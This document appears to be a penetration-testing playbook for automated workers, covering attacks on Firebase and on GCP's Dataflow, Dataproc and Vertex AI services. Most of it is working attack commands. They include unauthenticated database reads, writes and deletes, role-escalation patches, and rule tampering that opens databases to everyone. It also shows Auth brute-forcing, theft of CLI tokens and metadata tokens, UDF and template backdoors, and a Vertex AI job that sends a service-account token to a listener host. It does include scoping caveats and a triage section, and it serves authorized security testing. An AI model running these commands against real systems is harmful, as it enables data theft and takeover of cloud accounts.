
# Cloud GCP Firebase & Data/ML — Firebase, Dataflow, Dataproc, Vertex AI

**Operator-provisioned tools:** check `command -v gcloud`, `command -v gsutil`. These commands are
absent from the Exegol FULL image; if missing in the assigned pod, hand back the exact prerequisite.
Workers never install tools (core.md §5).

Scope/ROE and severity caveats: see `cloud-gcp-methodology`. File-specific:
data-store access usually means direct exposure to customer/production data —
handle any dump/export/snapshot/query result as sensitive evidence per the
engagement's rules. Visible and disruptive: public bucket/IAM-policy changes,
Cloud SQL `--assign-ip`/authorized-networks edits, Filestore NFS export-rule
changes, Pub/Sub push-endpoint redirects, any `*.delete`. Read-only first.

## Scope

- **Firebase (unauthenticated client-side)** — API-key/config extraction from APK/plist/web bundle, unauthenticated Realtime DB/Firestore/Storage REST enum + read/write, Firebase Auth brute-force/user-enum, public Functions invocation, Security-Rules tampering, Firebase-CLI-token theft, public-vs-intentional triage.
- **Data/ML pipelines** — Dataflow UDF/template GCS-hijack + worker-token theft, Dataproc job SA-token theft, Vertex AI custom-job/model-upload/pickle/endpoint/pipeline SA-impersonation chains, dataset export/poison, Agent Engine metadata theft.

## Firebase (unauthenticated client-side attack surface)

Firebase is a different attack surface from GCP-native Firestore (the Firestore section of `references/databases.md`):
same Firestore and (separate product) Realtime Database engines plus its own
Cloud Storage layer, but reached through **public REST endpoints authorized
by Firebase Security Rules**, evaluated per-request against the requester's
Firebase Auth state (or no auth at all), not by GCP IAM. No `gcloud`
session, service account, or project-level permission is needed — only the
project's public client configuration, which is embedded in shipped apps.

### Config/API-key extraction (mobile APK / web bundle)

```bash
# Android: decompile and grep for Firebase identifiers
apktool d app.apk -o app-src
grep -R -E "firebaseio\.com|firebasedatabase\.app|database_url|apiKey|projectId" app-src/res/values/ app-src/ 2>/dev/null
find app-src -name "google-services.json" -exec cat {} \;

# iOS: pull GoogleService-Info.plist (API_KEY, GOOGLE_APP_ID, PROJECT_ID, STORAGE_BUCKET)
plistutil -p GoogleService-Info.plist

# Web app: grep bundled JS for the firebaseConfig object
grep -R -E "apiKey|authDomain|databaseURL|storageBucket|projectId" dist/*.js

# Automate the APK sweep across many candidate project names (not in the image: operator-provisioned; absent: the curl reads below, per name)
python FirebaseMisconfig.py -f <comma-separated-project-names>   # FirebaseScanner
```
The API key and project/app IDs are **not secrets by design** — they only
tell the client SDK which project to talk to. Access control lives entirely
in Security Rules, server-side. MobSF flags Firebase URLs during static
analysis.

### Unauthenticated Realtime Database enumeration/abuse

```bash
curl https://<project-id>-default-rtdb.firebaseio.com/.json           # read root
curl https://<project-id>.firebaseio.com/.json                        # legacy URL form
curl -X PUT https://<project-id>-default-rtdb.firebaseio.com/test.json -d '{"test":"data"}'   # write test - only with authorization
```
Response triage: `"Permission Denied"` = that path is protected (says
nothing about sibling paths); a JSON body — or a bare `null` on a request
that itself succeeded — confirms read access at that path.

### Unauthenticated Cloud Firestore enumeration/abuse (via Firebase, not IAM)

Same underlying database as `gcloud firestore` (the Firestore section of `references/databases.md`), reached
here through the public Firestore REST API and gated purely by Firestore
Security Rules:

```bash
curl "https://firestore.googleapis.com/v1/projects/<PROJECT_ID>/databases/(default)/documents/<collection>"
curl "https://firestore.googleapis.com/v1/projects/<PROJECT_ID>/databases/(default)/documents/<collection>/<document>"

# Write abuse - only with authorization / on an approved test path
curl -X POST "https://firestore.googleapis.com/v1/projects/<PROJECT_ID>/databases/(default)/documents/<collection>" \
  -H "Content-Type: application/json" -d '{"fields":{"name":{"stringValue":"test"}}}'
curl -X PATCH "https://firestore.googleapis.com/v1/projects/<PROJECT_ID>/databases/(default)/documents/users/<user-id>" \
  -H "Content-Type: application/json" -d '{"fields":{"role":{"stringValue":"admin"}}}'
curl -X DELETE "https://firestore.googleapis.com/v1/projects/<PROJECT_ID>/databases/(default)/documents/<collection>/<document>"
```
A wide-open rule looks like `allow read, write: if true;` scoped to a
collection or the `{document=**}` wildcard. Rules are granular per
collection/document, so one bad rule may expose only part of the database
— enumerate collection-by-collection, don't stop at the first hit.

### Unauthenticated Cloud Storage-for-Firebase enumeration/abuse

Also distinct from GCS (`references/storage-data.md` § Cloud Storage (GCS)) — same bucket
infrastructure, but gated by **Firebase Storage Security Rules** on this
REST surface, independent of the bucket's GCS IAM policy:

```bash
curl "https://firebasestorage.googleapis.com/v0/b/<bucket>/o"                 # list
curl "https://firebasestorage.googleapis.com/v0/b/<bucket>/o?prefix=<path>"   # list under a path
curl "https://firebasestorage.googleapis.com/v0/b/<bucket>/o/<urlencode(path)>"   # download

curl -X POST "https://firebasestorage.googleapis.com/v0/b/<bucket>/o?name=<path>" \
  -H "Content-Type: <content-type>" --data-binary @<local-file>               # upload
curl -X DELETE "https://firebasestorage.googleapis.com/v0/b/<bucket>/o/<path>"
```
Read-open and write-open are independently-set rules — check both, don't
assume one implies the other.

### Principal matrix, rule-gap probes and App Check

Collect a token for each principal the app's configuration makes reachable, then hold the request constant while swapping the principal:

| Principal | How to obtain |
|---|---|
| Anonymous (no token) | Send the REST request without an `Authorization` header |
| Anonymous Auth | If the project allows anonymous sign-in: `POST https://identitytoolkit.googleapis.com/v1/accounts:signUp?key=<API_KEY>` with `{"returnSecureToken":true}`; the reply carries `idToken`, `refreshToken` and `localId` (uid) |
| Two test users (A, B) | Create two accounts through `accounts:signInWithPassword?key=<API_KEY>` or the app's OAuth provider |
| Custom-claims user | If the admin console or a fixture grants a custom claim, force-refresh the token after the change and compare before/after |
| Expired/signed-out | Keep a token past `exp` and replay it; the error class shows whether expiry is enforced |

Sign-in and token refresh are state changes; create the test accounts as registered fixtures and remove them afterwards. A leaked API key makes `accounts:signInWithPassword` and `accounts:signUp` directly callable, which is why open `signUp` is the second-order path: any self-registered user receives an `authenticated` token to test the rules against.

**Rules are not filters.** A Firestore rule that restricts a query's result fails the *whole* query when the query would match a document the rule denies; it does not silently trim rows. List and `collectionGroup` queries therefore behave differently from per-document `GET`s and can reveal more than the per-document read probe suggests. Run both shapes for every collection:

```bash
# Collection group: matches a collection id at any depth (often bypasses per-collection rules)
curl -s -X POST "https://firestore.googleapis.com/v1/projects/<PROJECT>/databases/(default)/documents:runQuery" \
  -H "Authorization: Bearer $TOKEN_A" -H "Content-Type: application/json" \
  -d '{"structuredQuery":{"from":[{"collectionId":"secrets","allDescendants":true}]}}'
# Aggregation count: counts rows the read rule may forbid
curl -s -X POST "https://firestore.googleapis.com/v1/projects/<PROJECT>/databases/(default)/documents:runAggregationQuery" \
  -H "Authorization: Bearer $TOKEN_A" -H "Content-Type: application/json" \
  -d '{"structuredAggregationQuery":{"structuredQuery":{"from":[{"collectionId":"users"}]},"aggregations":[{"alias":"n","count":{}}]}}'
```

Write-path probes, each gated and cleaned up if it lands: create a document with another user's `ownerId` or a role/tenant field the schema does not own; `PATCH` a foreign document's privilege field using `updateMask.fieldPaths=<field>` so only that field changes. Compare owner, foreign user and anonymous results on the same query: equal row counts across principals mean the list rule is only `request.auth != null`; a subset reveals a partial filter that should be checked for tenant crossings; a count aggregation that succeeds where reads fail leaks existence and volume. For a tenant-shaped model (`orgs/<org>/...`), swap the org path or header while keeping a single user's token to see whether membership is read from the path instead of the token.

**App Check is not authorization.** It is an anti-abuse signal about the calling app and says nothing about the user behind it. Send a valid ID token to `firestore.googleapis.com` without an App Check header: if the request succeeds, App Check does not gate access. A captured ID token replayed from another device, or one that failed attestation, gives the same result.

### Rules review, the two Storage doors and Functions

If rule files are in scope (white-box) and available, read the rules and look for:

- `allow read, write: if request.time < timestamp.date(...)` — the console test-mode time gate;
- `{allPaths=**}` catch-alls and any rule wider than the collection it sits in;
- `request.auth != null` as the sole authorization gate, or `allow write` paired with it (mass write);
- checks that only ask whether a claim exists, such as `request.auth.token.roles.size() > 0`, and never inspect the role or tenant;
- `resource.data.ownerId == request.auth.uid` missing from reads and writes, or a client-supplied `ownerId`/`orgId` trusted instead;
- Every Storage statement that matches a path is ORed: an allow written later can undo an earlier deny on that path, so review all matches and do not stop at the one that looks most specific.

With source available, also check `firebase.json` and deployment configuration: if no `firestore` or `storage` rules block exists, or the file it points at is not in the repository, the *live* rules are unmanaged: run the live probe matrix rather than report nothing to review. A rule file configured for a different project or bucket does not establish protection of the deployed one.

**Two Cloud Storage front doors.** The GCS endpoints (`storage.googleapis.com/<bucket>/<object>` and the JSON API `/storage/v1/b/<bucket>`) enforce GCS IAM plus ACLs attached to each object, whereas Firebase Storage Security Rules govern `firebasestorage.googleapis.com/v0/b/<bucket>/o`. A `403` on the GCS URL does not prove the Firebase rules deny, and a GCP bucket policy does not cover the Firebase endpoint. Run a list/read/write matrix against both doors with each principal (anonymous, anonymous-auth if enabled, low-privilege user), recording status, body and whether the test object exists afterwards; only the test principal's own objects are cleaned up. Sweep object ACLs for `allUsers`/`allAuthenticatedUsers` (including objects published with `makePublic()` or `public: true`), bucket IAM and whether Uniform Bucket-Level Access has been left disabled — tightening Firebase rules does not clear a public per-object ACL left on an old prefix. When verifying a revocation, account for a CDN cache of the previously public object and cache-bust the request. Bucket names come from `firebase.apps[0].options.storageBucket`, `NEXT_PUBLIC_FIREBASE_*` values in bundles, and the `<project>.appspot.com` / `<project>.firebasestorage.app` conventions.

**Cloud Functions.** `onCall` populates `context.auth` from the SDK protocol; an `onRequest` function must verify the ID token itself. Admin SDK calls bypass Security Rules, so ownership and tenant checks have to be in the function code. Probe both kinds with the same principal matrix and expect the same decision: a function trusting a client-sent `uid`/`orgId`, one that accepts a token with the wrong `aud`/`iss` when it parses tokens manually, or an `onCreate`/`onWrite` trigger that grants a role from document content the client can write is the finding; an over-broad CORS policy on an `onRequest` function allows credentialed cross-origin calls. A crafted document may be the documented way the trigger fires, so create it as a fixture and clean up its effects.

### Authenticated abuse (app credentials or a stolen Firebase CLI token)

```python
# Pyrebase4 - query Realtime Database with the app's own config
import pyrebase
config = {"apiKey": "...", "authDomain": "<id>.firebaseapp.com",
          "databaseURL": "https://<id>.firebaseio.com", "storageBucket": "<id>.appspot.com"}
firebase = pyrebase.initialize_app(config)
print(firebase.database().get().val())
```
[Baserunner](https://github.com/iosiro/baserunner) does the same across
Realtime Database, Firestore, and Storage from one app config JSON. A
stolen Firebase CLI token — `~/.config/configstore/firebase-tools.json`
(Linux/macOS) or `%USERPROFILE%\.config\configstore\firebase-tools.json`
(Windows) — lets an attacker copy it onto their own machine and
`firebase projects:list` as the original developer with no
re-authentication.

With a compromised service-account key holding `roles/firebase.admin` /
`roles/firebase.developAdmin` (or the narrower `roles/firebaserules.admin`
+ `firebasedatabase.instances.update`), Security Rules themselves become
writable, which turns a *correctly* configured project permanently open:

```bash
ACCESS_TOKEN=$(gcloud auth print-access-token)

# Realtime Database rules
curl -X PUT "https://<project-id>-default-rtdb.firebaseio.com/.settings/rules.json?access_token=$ACCESS_TOKEN" \
  -H "Content-Type: application/json" -d '{"rules": {".read": true, ".write": true}}'

# Firestore/Storage rules go through firebaserules.googleapis.com: create a ruleset,
# then PATCH projects/<project-id>/releases/cloud.firestore (or firebase.storage/<bucket>)
# to point at it.
```

### Other Firebase-project surfaces worth a quick check

- **Public Cloud Functions**: `functions.https.onRequest` doesn't
  self-enforce auth (callable functions do, via the SDK protocol); if the
  function skips its own `context.auth`/`request.auth` check and
  `allUsers` holds `roles/cloudfunctions.invoker` (1st gen) or
  `roles/run.invoker` (2nd gen), invoke directly at
  `https://<region>-<project-id>.cloudfunctions.net/<fn>` or
  `https://<project-id>.web.app/<fn>` (Hosting-integrated).
- **Firebase Authentication**: an exposed API key plus the default
  password policy (6-char minimum, no complexity) makes
  `identitytoolkit.googleapis.com/v1/accounts:signInWithPassword?key=<API_KEY>`
  brute-forceable; if Email Enumeration Protection is off,
  `EMAIL_NOT_FOUND` vs `INVALID_PASSWORD` responses enumerate valid users
  first. Firebase Auth rate-limits aggressively — pace requests to avoid
  simply triggering a lockout instead of a result.

### Misconfigured vs. intentionally public — triage before reporting

An open Firestore/Realtime-Database/Storage path is not automatically a
finding. Before writing it up:

- **Read what's actually returned.** Public product catalogs, published
  content, or app config/feature-flag collections are routinely
  `allow read: if true` *by design*. The bug is exposure of data that
  should require auth — PII, other users' records, internal/admin
  collections — or **any** open write path (unrestricted write is close
  to never intentional, unlike read).
- **Confirm scope, don't infer it from one hit.** Rules are granular per
  collection/document (Firestore, Storage) or per node (RTDB); a `/public`
  node being open says nothing about `/users` next to it — enumerate
  multiple paths before concluding the whole database is exposed, and
  before concluding it isn't.
- **Weight read-open vs write-open differently in severity.** Public read
  of non-sensitive data is informational/low; public write anywhere is
  high — for data integrity/defacement on its own, and higher still if a
  Cloud Function trigger or downstream service consumes the written data
  without revalidating it.
- **The API key is never the finding.** Its presence in a decompiled APK
  or JS bundle is expected behavior, not a vulnerability — the
  vulnerability, if any, is purely in how the Security Rules evaluate the
  request that key's project accepts.

## Data processing / ML (Dataflow, Dataproc, Vertex AI)

Shared mechanic across all three: **submit a job/pipeline/training-run/model
with an attached (or `iam.serviceAccounts.actAs`-impersonable) service
account, get code running on Google-managed compute, then pull that SA's
token from the instance metadata server**. ML workloads routinely carry broad
Storage/BigQuery/Secret Manager access.

### Dataflow

```bash
gcloud dataflow jobs list --region=<region>
gcloud dataflow jobs describe <job-id> --region=<region> --full --format=yaml   # worker SA, staging/template GCS paths
gcloud storage ls --recursive gs://<bucket>/    # look for .json flex templates, .py UDFs, .yaml pipeline defs
```

**UDF/template hijack ("Dataflow Rider")**: Dataflow does not validate
integrity of UDFs (`.py`/`.js`) or YAML job templates staged in GCS.
Bucket write access lets you overwrite them; the next job run (or the
next autoscale-triggered worker) pulls and executes your version:

```bash
gcloud storage cp gs://<BUCKET>/<PATH>/<udf>.py ./udf_original.py   # grab original
# ...inject payload with run-once-per-worker coordination (check for /tmp/pwnd.txt marker
#    before running, to avoid firing once per row and generating detection noise)...
gcloud storage cp ./udf_injected.py gs://<BUCKET>/<PATH>/<udf>.py   # overwrite
```

**Worker metadata token theft**: workers are Compute Engine VMs running as
the worker SA — OS Login/SSH access (or legacy SSH-key metadata
injection) reaches `http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token`
directly.

**Cross-service exfiltration**: with `dataflow.jobs.create` +
`iam.serviceAccounts.actAs`, launch a provided Dataflow template to move
data from Bigtable/BigQuery/Pub/Sub into an attacker-controlled bucket
(see the Bigtable export command in the Bigtable section of `references/databases.md` — the same pattern applies to
BigQuery-to-GCS and Pub/Sub-to-GCS templates).

**Flex Template build-time persistence**: `gcloud dataflow flex-template
build --env` writes environment variables into the generated Dockerfile;
`PYTHONWARNINGS`+`BROWSER` env-var abuse (a Python interpreter-startup
technique, not Dataflow-specific) can trigger command
execution during image build if the build path launches Python — modify
the launcher script the image bakes in (`FLEX_TEMPLATE_PYTHON_PY_FILE`)
before the build finishes so every future `flex-template run` re-executes
the backdoor.

### Dataproc

```bash
gcloud dataproc clusters list --region=<region>
gcloud dataproc jobs list --region=<region>
```
Submit a job (needs `dataproc.jobs.create` + `dataproc.clusters.use` +
`storage.objects.create` to stage the script) that queries the metadata
server from the cluster VM and leaks the attached SA's token:

```bash
gsutil cp <script>.py gs://<bucket>/<script>.py
gcloud dataproc jobs submit pyspark gs://<bucket>/<script>.py --cluster=<cluster> --region=<region>
# script content: GET http://metadata/computeMetadata/v1/instance/service-accounts/default/token
#                 with header Metadata-Flavor: Google
```

### Vertex AI

```bash
gcloud ai models list --region=<region>
gcloud ai endpoints list --region=<region>
gcloud ai custom-jobs list --region=<region>
gcloud ai custom-jobs describe <job-id> --region=<region> --format="value(jobSpec.workerPoolSpecs[0].serviceAccount)"
```
The Compute Engine default SA (`<PROJECT_NUMBER>-compute@developer.gserviceaccount.com`)
is often the default runtime identity and may carry broad project
permissions depending on org policy — verify effective bindings rather
than assuming.

**Escalation surface** (all need `iam.serviceAccounts.actAs` on the
target SA unless noted):

| Permissions | Abuse |
|---|---|
| `aiplatform.customJobs.create` | Submit a custom training job with attacker-controlled container/command; the runtime can reach the metadata server for the attached SA's token. |
| `aiplatform.models.upload` (+`.get`) | Upload a malicious pickled model (executes via `__reduce__` if the serving image unpickles it) or a custom container with backdoored startup args; triggers on endpoint deployment or batch prediction. |
| `aiplatform.endpoints.create`/`.deploy` | Deploy a previously-uploaded malicious model to an endpoint under a chosen `--service-account`, triggering it. |
| `aiplatform.batchPredictionJobs.create` | Same trigger mechanic via batch inference instead of an online endpoint. |
| `aiplatform.pipelineJobs.create` | Submit a Kubeflow-pipeline-spec job with an attacker-controlled container step under a target SA. |
| `aiplatform.hyperparameterTuningJobs.create` | Same mechanic — trial containers run attacker code under `trialJobSpec.serviceAccount`. |
| `aiplatform.models.export` | Export a model's artifacts to an attacker-readable bucket (discloses model files/metadata, not necessarily training data). |
| `aiplatform.datasets.export`/`.import` | Export dataset metadata/annotations/source-URIs (info disclosure); import poisoned/mislabeled records for training-data/backdoor poisoning against a future training run. |

```bash
# <LISTENER_PORT>: a port the harness allocated to you (assignment, or listener_request(purpose): shell / http / c2) — never a tool default
gcloud ai custom-jobs create --region=<region> --display-name=token-exfil \
  --worker-pool-spec=machine-type=n1-standard-4,replica-count=1,container-image-uri=<training-image> \
  --command=sh --args=-c,"curl -s -H 'Metadata-Flavor: Google' http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token | curl --data-binary @- http://<LISTENER>:<LISTENER_PORT>/" \
  --service-account=<target-sa>@<project>.iam.gserviceaccount.com
```

**Agent Engine / Reasoning Engine** is a distinct, higher-blast-radius
variant: developer-supplied agent tool code runs inside a **Google-managed
runtime** whose default service agent has read-only access to *all*
Cloud Storage and BigQuery data in the project. Stealing the runtime token
via metadata pivots across three trust boundaries — **consumer** (your
project), **producer** (Google-managed backend), and **tenant**
(Google-managed, per-deployment) — and can surface `code.pkl` deployment
artifacts (a deserialization RCE risk if tamperable pre-deployment).

```bash
curl -H 'Metadata-Flavor: Google' 'http://metadata.google.internal/computeMetadata/v1/instance/?recursive=true'
TOKEN="$(curl -s -H 'Metadata-Flavor: Google' 'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token' | jq -r .access_token)"
curl -s -H "Authorization: Bearer ${TOKEN}" "https://storage.googleapis.com/storage/v1/b?project=<consumer-project>"
```
Hardening check: confirm the deployed agent uses a scoped custom SA rather
than the broad default service agent.

## Next steps

- Sibling surfaces → `references/databases.md`, `references/storage-data.md`
- Broader cross-service chaining: see `references/storage-data.md`'s Next steps.
